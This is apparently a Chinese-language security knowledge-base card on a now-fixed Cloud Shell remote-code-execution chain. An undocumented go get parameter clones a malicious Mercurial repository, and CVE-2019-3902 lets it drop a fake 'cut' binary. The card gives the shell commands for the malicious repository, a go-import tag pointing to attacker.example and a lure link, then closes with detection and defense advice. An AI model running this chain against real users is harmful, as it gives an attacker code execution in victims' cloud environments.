---
id: cloud-cloudshell-go-get-mercurial-symlink-subrepo-cut-hijack
title: 云 Shell cloudshell_go_get_repo 经 go-import 克隆恶意 hg 仓库：CVE-2019-3902 符号链接+子仓库越界写文件劫持 cloudshell_open 调用的 cut 命令
type: scenario
domain: cloud
path: cloud
technique: cloudshell-go-get-mercurial-symlink-subrepo-cut-hijack
tags:
- cloud
- cloud-shell
- go
- mercurial
- subrepo
- symlink
- path-traversal
- cve-2019-3902
- rce
cve:
- CVE-2019-3902
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1235
  verified_at: '2026-12-14T08:33:36+08:00'
  notes: 已对照原文与13张图片核对；go-import hg克隆、CVE-2019-3902符号链接+subrepo越界写cut、wall广播执行均与原文一致；已修正为cloudshell_open的go env GOPATH|cut调用被劫持
url: /docs/cloud/cloud-cloudshell-go-get-mercurial-symlink-subrepo-cut-hijack/
draft: false
kb_aliases:
- go get RCE
- cloudshell_go_get_repo
- Mercurial 子仓库路径穿越
- CVE-2019-3902
- cut 命令劫持
---

## 一句话结论

云 Shell 的 `cloudshell_open` 支持未公开的 `cloudshell_go_get_repo` 参数，只按 `[a-zA-Z0-9/._:-]` 做字符白名单校验后执行 `go get`；攻击者用 `go-import` meta 标签让 `go get` 克隆自己服务器上的 Mercurial 仓库，仓库中的符号链接 + subrepo 利用 CVE-2019-3902 把恶意文件写到仓库边界之外，随后 `cloudshell_open` 在 `go get` 之后执行 `go env GOPATH | cut -d ':' -f 1`，调用被覆盖的 `cut` 命令，在受害者 Cloud Shell 内执行任意代码。

## 原理

- **未公开参数进入 go get**：处理 GET 参数的 JS 里列出了文档中没有的 `cloudshell_go_get_repo`；`cloudshell_open` 对该参数做正则白名单校验（只允许 URL 字符）后执行 `go get -- "$cloudshell_go_get_repo"`，字符白名单不能阻止指向攻击者控制的合法 URL。
- **go get 支持 hg**：`go get` 按目标 URL 拉取 `go-import` meta 标签，标签可声明 VCS 为 `hg` 并给出仓库地址，于是 `go get` 会调用 Mercurial 客户端克隆攻击者仓库。
- **CVE-2019-3902 越界写**：Mercurial 客户端的路径检查缺陷允许恶意仓库借符号链接 + subrepo（`.hgsub`）把文件写到仓库目录之外。PoC 在仓库中创建指向 `../../../bin` 的符号链接 `bin` 并声明同名 subrepo，提交后 `hg` 会把文件写进链接目标，从而在仓库边界外落盘一个可控的 `cut` 脚本。
- **命令劫持**：`cloudshell_open` 在 `go get` 克隆完成后立即执行 `go env GOPATH | cut -d ':' -f 1` 取 GOPATH；被写到预期查找位置的恶意 `cut` 被执行，等价于在受害者 Cloud Shell 中任意命令执行（原文 PoC 用 `wall` 广播 `You have been pwned!` 证明）。
- 平台已修复该链；CVE-2019-3902 是 Mercurial 侧的已知漏洞，原文利用时所用镜像的扫描结果也列出了该 CVE。

## 触发条件

- 目标云 Shell 暴露 `cloudshell_go_get_repo`（或类似"一键 go get"）能力，且只做字符级白名单。
- `go get` 所在环境允许通过 `go-import` meta 使用 hg，且 Mercurial 客户端存在 CVE-2019-3902（未修复版本）。
- 攻击者可托管 HTTP 页面与 hg 仓库，并能构造可越界写的恶意仓库。
- 受害者点击链接/执行 `cloudshell_open --go_get`。

## 利用步骤

1. 在攻击者服务器构造恶意 hg 仓库（原文 PoC 逻辑）：

```sh
mkdir hgrepo && hg init hgrepo/root && cd hgrepo/root
ln -s ../../../bin
hg ci -qAm 'add symlink "bin"'
hg init ../../../bin
echo 'bin = bin' >> .hgsub
hg ci -qAm 'add subrepo "bin"'
cd ../../../bin
printf '#!/bin/sh\nwall You have been pwned!\n' > cut
chmod +x cut
hg add cut && hg commit -m "evil cut bin"
```

2. 在 Web 根放置 `go-import` meta 页面，声明 VCS 为 hg：

```html
<meta name="go-import" content="attacker.example/go.html hg https://attacker.example/hgrepo/root">
```

3. 构造 Cloud Shell 链接并诱导受害者打开：

```text
https://ssh.cloud.google.com/cloudshell/editor?cloudshell_go_get_repo=https://attacker.example/go.html
```

4. 受害者环境执行 `go get` → 克隆恶意 hg 仓库 → 越界写入 `cut` → cloudshell_open 的 `go env GOPATH | cut` 调用被覆盖的 `cut` 执行恶意脚本；原文终端出现 `wall` 广播的 `You have been pwned!`。

## PoC

恶意仓库构造与 `go-import` meta 见利用步骤；核心是 `.hgsub` 中的 subrepo 名与指向仓库外的符号链接同名，使 Mercurial 把 subrepo 内容写进符号链接目标（`../../../bin`），在其中落盘可执行的 `cut`。

## 变体与关联

- 其他"包管理器/CLI 自动拉取攻击者仓库"的投递面：`go get` 的其它 VCS（git/svn/bzr）、语言包管理器依赖混淆与恶意包。
- 云 Shell 其他一键参数链：`cloudshell_git_repo` + `cloudshell_working_dir` 触发裸仓库钩子（见同目录裸仓库 hooks 卡）、`open_in_editor` 触发语言服务器导入执行（见同目录语言服务器卡）。
- 边界：Mercurial 已修复 CVE-2019-3902 时不成立；`go get` 不调用外部 `cut` 或 PATH 中先命中系统 `cut` 时劫持失败；平台移除 `cloudshell_go_get_repo` 后此链失效。

## 检测与防御

- **平台侧**：移除或严格限制 `cloudshell_go_get_repo` 等未公开参数；`go get` 在沙箱中执行并固定 PATH、使用绝对路径调用系统工具；镜像及时更新 Mercurial 等依赖。
- **用户侧**：不要对来源不明的 `go get` 一键链接操作；在 Cloud Shell 中执行 `go get` 前确认目标仓库可信。
- **检测**：Cloud Shell 中出现指向陌生域名的 `go get`、hg 克隆与 `.hgsub`/符号链接异常；仓库目录外出现新增可执行文件；`go get` 期间调用 `cut` 等外部命令的进程链与异常外联。
